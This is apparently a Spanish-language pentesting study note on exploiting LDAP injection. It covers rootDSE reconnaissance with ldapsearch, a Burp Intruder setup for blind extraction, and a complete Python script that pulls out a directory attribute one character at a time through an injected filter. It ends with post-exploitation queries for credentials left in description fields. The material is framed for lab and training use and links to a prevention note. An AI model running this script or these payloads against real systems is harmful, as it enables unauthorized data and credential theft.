---
tags:
  - Web/Red-Team
  - LDAP
  - Pentesting/Enumeracion
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "El sub-tema sin explotador estándar: cómo montar el oráculo en Burp Intruder, el script de extracción con sus controles y ldapsearch tras el bypass"
Fecha de actualización: 2026-12-27
Nota previa: "[[04 - Evasión de filtros en LDAP Injection]]"
Nota siguiente: "[[06 - Prevención de LDAP Injection]]"
Area: "[[LDAP Injection.base|LDAP Injection]]"
---

<mark style="background: #FFB8EBA6;">A diferencia de la SQLi (`sqlmap`) o la XPath (`XCat`), la LDAP injection no tiene un explotador estándar de facto</mark>, y conviene saberlo antes de perder una tarde buscándolo. Comprobado el 2026-12-27 contra la fuente primaria: el catálogo DAST de `nuclei` tiene categorías para `cmdi`, `sqli`, `ssti`, `ssrf`, `xss`, `xxe`, `lfi`, `rfi`, `crlf`, `csti` y `redirect`, e incluso una plantilla `xpath-error-based.yaml` — pero **ninguna de inyección LDAP**. No hay botón de "dump".

Lo que sí hay es un procedimiento repetible. Esta nota es ese procedimiento.

# 1 · Reconocimiento del directorio, si llegas al puerto

Antes de atacar la aplicación: si en el pentest tienes visibilidad del 389/636, el **rootDSE** te ahorra adivinar. Se consulta sin credenciales con `-s base -b ""`:

```shell-session
$ ldapsearch -x -H ldap://10.10.10.5:389 -s base -b "" \
    namingContexts supportedFeatures supportedControl supportedLDAPVersion subschemaSubentry
```

| Atributo | Para qué te sirve |
| - | - |
| `namingContexts` | La **base del árbol** (`dc=example,dc=htb`): te da el sufijo que necesitan todos los `payloads` de DN |
| <mark style="background: #FFB86CA6;">`supportedFeatures`</mark> | Si aparece `1.3.6.1.4.1.4203.1.5.3`, <mark style="background: #FFB86CA6;">`(&)` y `(\|)` funcionan</mark>; si no, usa las tautologías portables de la [[02 - Bypass de autenticación con LDAP\|nota 02]] |
| `supportedControl` | Paginación (`1.2.840.113556.1.4.319`) y otros controles |
| `subschemaSubentry` | La rama del esquema: desde ahí sabes **qué atributos existen y con qué reglas**, que es lo que resuelve el problema del `Undefined` |

<mark style="background: #8000E1A6;">Ese `subschemaSubentry` es la pieza que convierte una extracción ciega a tientas en una dirigida</mark>: con el esquema en la mano sabes si un atributo tiene regla `ORDERING` antes de gastar peticiones en una búsqueda binaria que iba a devolver `Undefined` para siempre.

```shell-session
$ ldapsearch -x -H ldap://10.10.10.5 -s base -b "cn=Subschema" attributeTypes matchingRules
```

# 2 · Burp Suite / Caido — el caballo de batalla

No hay herramienta dominante, así que el proxy **es** la herramienta. Lo que importa es la configuración, no el nombre.

**Repeater** para fijar el contexto: aislar qué carácter rompe el filtro (nota 01), confirmar el oráculo con un control positivo y uno negativo, y ajustar la estructura del `payload`. Una variable por petición.

**Intruder** para la extracción. La configuración que de verdad se usa:

| Pieza | Valor | Por qué |
| - | - | - |
| Attack type | **Cluster bomb** | Dos posiciones: índice de carácter × charset. 2 payload sets |
| Payload set 1 | La posición (prefijo ya conocido) | Se reconstruye entre iteraciones |
| Payload set 2 | El charset (`a-z0-9` + especiales) | 70 valores típicos |
| **Grep - Match** | La cadena del oráculo (`User not found`, `Maintenance`) | <mark style="background: #FF5582A6;">Sin esto tienes que leer 70 respuestas a ojo</mark>: con esto, una columna de ✅/❌ |
| **Resource pool** | 1 petición concurrente + retardo | Respeta el *rate limit*; una cuenta bloqueada es un incidente |
| Payload encoding | `(`, `)`, `*`, `&`, `\|` URL-encoded | O el `&` parte tu `payload` en dos parámetros |

> [!important]+ `Grep - Extract` convierte Intruder en extractor
> Si la respuesta refleja **algún** dato (un contador de resultados, el nombre del primer usuario encontrado), configurar `Grep - Extract` sobre ese fragmento te da el valor en una columna de la tabla de resultados. <mark style="background: #8000E1A6;">Pasas de "¿hubo resultado?" a "¿cuál fue?" sin escribir una línea de código</mark> — ver [[08 - Fuzzing web - Burp Intruder y ZAP Fuzzer|Intruder]]. Es el salto de calidad más barato del sub-tema.

La **aritmética** antes de lanzar: Cluster bomb con 20 posiciones × 70 caracteres son 1.400 peticiones por atributo. A 1 petición/segundo con retardo, 23 minutos. Con búsqueda binaria por rangos, ~140 peticiones. <mark style="background: #FFB86CA6;">Haz la cuenta antes, no después del baneo</mark>.

# 3 · El script de extracción, con sus controles

Para extracción ciega seria, un script propio gana a Intruder porque puede hacer búsqueda binaria y validarse a sí mismo. El esqueleto que de verdad se usa —lo importante no es el bucle, son **los tres controles**:

```python
#!/usr/bin/env python3
"""Extracción ciega de un atributo vía LDAP injection.
   Inyección en 'username'; oráculo = ausencia de ORACLE_FALSE en la respuesta."""
import requests, string, sys

URL          = "https://target.htb/login"
USER         = "htb-stdnt"        # entrada válida conocida
ATTR         = "description"      # atributo objetivo
ORACLE_FALSE = "Invalid credentials"
CHARSET      = string.ascii_lowercase + string.digits + "_-.@!$"

s = requests.Session()

def probe(filter_fragment: str) -> bool:
    """True = el filtro inyectado devolvió al menos una entrada."""
    payload = f"{USER})(|({filter_fragment})"
    r = s.post(URL, data={"username": payload, "password": "invalid)"}, timeout=10)
    return ORACLE_FALSE not in r.text

# --- Control 1: positivo. Si esto falla, el oráculo no existe y todo lo demás es ruido.
assert probe(f"uid={USER}"), "ORÁCULO ROTO: un filtro verdadero no da positivo"
# --- Control 2: negativo. Descarta que la app responda siempre igual.
assert not probe("uid=noexiste-zzz99"), "ORÁCULO ROTO: un filtro falso da positivo"
# --- Control 3: el atributo está presente (si no, todo serán Undefined silenciosos).
if not probe(f"{ATTR}=*"):
    sys.exit(f"'{ATTR}' no está presente en la entrada (o no hay acceso 'search')")

print("[+] Oráculo validado. Extrayendo…")
value, n = "", 0
while True:
    for c in CHARSET:
        n += 1
        if probe(f"{ATTR}={value}{c}*"):
            value += c
            print(f"\r[{n:5d} peticiones] {value}", end="", flush=True)
            break
    else:
        break   # ningún carácter encaja: fin del valor
print(f"\n[+] {ATTR} = {value}  ({n} peticiones)")
```

> [!warning]+ Los `assert` no son adorno
> Son la diferencia entre una extracción y una tarde perdida. Por la [[03 - Exfiltración de datos y explotación ciega|lógica de tres valores de RFC 4511]], <mark style="background: #FF5582A6;">un `Undefined` y un `FALSE` producen la misma respuesta y el servidor tiene prohibido avisarte</mark>. Sin control positivo, un bucle que devuelve siempre negativo parece "el valor no empieza por ninguna letra" cuando en realidad el oráculo nunca funcionó. Es el fallo número uno en la explotación ciega de LDAP.

Para la variante con búsqueda binaria basta cambiar `probe(f"{ATTR}={value}{c}*")` por comparaciones `>=` sobre el punto medio del charset, con la advertencia de la regla `ORDERING`.

# 4 · Librerías: para atacar y para arreglar

| Librería | Uso ofensivo | Función de escape (defensiva) |
| - | - | - |
| `ldap3` (Python) | Consultar el directorio tras el bypass; parsear el esquema | `ldap3.utils.conv.escape_filter_chars()` |
| `python-ldap` | Ídem, binding al C API de OpenLDAP | `ldap.filter.escape_filter_chars()` · `ldap.dn.escape_dn_chars()` |
| `ldapjs` (Node) | Montar un **servidor LDAP falso** para pruebas de laboratorio | — |

<mark style="background: #ADCCFFA6;">Montar un OpenLDAP local en Docker y reproducir el filtro vulnerable es lo que permite desarrollar el `payload` sin gastar peticiones contra el objetivo</mark> — la misma regla de oro de siempre:

```shell-session
$ docker run -p 389:389 --name ldap-lab \
    -e LDAP_ORGANISATION="Lab" -e LDAP_DOMAIN="lab.htb" \
    -e LDAP_ADMIN_PASSWORD="lab" -d osixia/openldap:latest
$ ldapsearch -x -H ldap://localhost -D "cn=admin,dc=lab,dc=htb" -w lab -b "dc=lab,dc=htb"
```

# 5 · Post-explotación: `ldapsearch` a fondo

Conseguidas credenciales o un bind, el directorio se interroga directamente. Los flags que importan:

```shell-session
$ ldapsearch -x -H ldap://target:389 \
    -D "cn=svc-app,ou=services,dc=example,dc=htb" -w 'Passw0rd!' \
    -b "dc=example,dc=htb" \
    -E pr=1000/noprompt \
    "(&(objectClass=person)(description=*))" dn description memberOf
```

| Flag | Qué hace | Por qué importa |
| - | - | - |
| `-x` | Autenticación simple (en vez de SASL) | Lo que hace la mayoría de apps |
| `-D` / `-w` / `-W` | DN de bind / contraseña / pedirla por consola | <mark style="background: #FF5582A6;">`-w` deja la contraseña en el historial</mark>: usa `-W` o `-y fichero` |
| `-b` | Base de búsqueda | Sale del `namingContexts` del rootDSE |
| `-s base\|one\|sub` | Alcance | `base` para el rootDSE, `sub` para recorrer el árbol |
| <mark style="background: #FFB86CA6;">`-E pr=1000/noprompt`</mark> | Paginación | <mark style="background: #FFB86CA6;">Sin esto, AD corta en 1.000 entradas</mark> y crees que el dominio es pequeño |
| `-LLL` | Salida LDIF limpia, sin comentarios | Parseable |
| Lista de atributos al final | Solo los que pides | Menos ruido en el log del DS y respuestas más rápidas |

> [!success]+ El filtro que más rinde nada más entrar
> `(&(objectClass=person)(description=*))` — todas las personas que tienen algo escrito en `description`. En la mayoría de directorios corporativos, de ahí salen contraseñas temporales, notas de altas y referencias a sistemas internos. Para el equivalente en AD, con los filtros de alto valor (UAC, delegación, Kerberoast, LAPS), ver [[13 - LDAP en Active Directory]].

# 6 · Lo que no existe, y qué poner en su lugar

| Lo que buscarías | Realidad verificada | Sustituto |
| - | - | - |
| Un `sqlmap` para LDAP | No existe | Script de la §3 |
| Plantilla `nuclei` de LDAP injection | <mark style="background: #FF5582A6;">No hay ninguna en el catálogo DAST</mark> | `ffuf`/Intruder sobre los parámetros candidatos + plantillas de CVE concretas |
| Escáner específico | Burp Pro trae *checks* de LDAP injection en el scanner activo | Burp Pro / Caido + confirmación manual |
| Catálogo de payloads | [PayloadsAllTheThings — LDAP Injection](https://swisskyrepo.github.io/PayloadsAllTheThings/LDAP%20Injection/) | Alimenta Intruder con él |

> [!important]+ Sin herramienta dominante, el manual manda
> Es la excepción a la regla de que "la herramienta acelera". <mark style="background: #8000E1A6;">Saber construir el comodín, el componente `OR` inyectado, la tautología portable y la búsqueda binaria por rangos es lo que permite explotar</mark>, porque no hay automatización fiable que lo haga por ti. Aquí la herramienta eres tú más cincuenta líneas de Python — y la parte que no se improvisa son los controles del oráculo.

Cerrado el lado ofensivo, el defensivo: [[06 - Prevención de LDAP Injection]].

> [!info]+ Fuentes
> Catálogo DAST de nuclei verificado contra la [API de contenidos de GitHub](https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities) el 2026-12-27 · [`ldapsearch(1)` — OpenLDAP](https://www.openldap.org/software/man.cgi?query=ldapsearch) · paginación en AD: [MS-ADTS, control `1.2.840.113556.1.4.319`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/) · [PayloadsAllTheThings](https://swisskyrepo.github.io/PayloadsAllTheThings/LDAP%20Injection/).
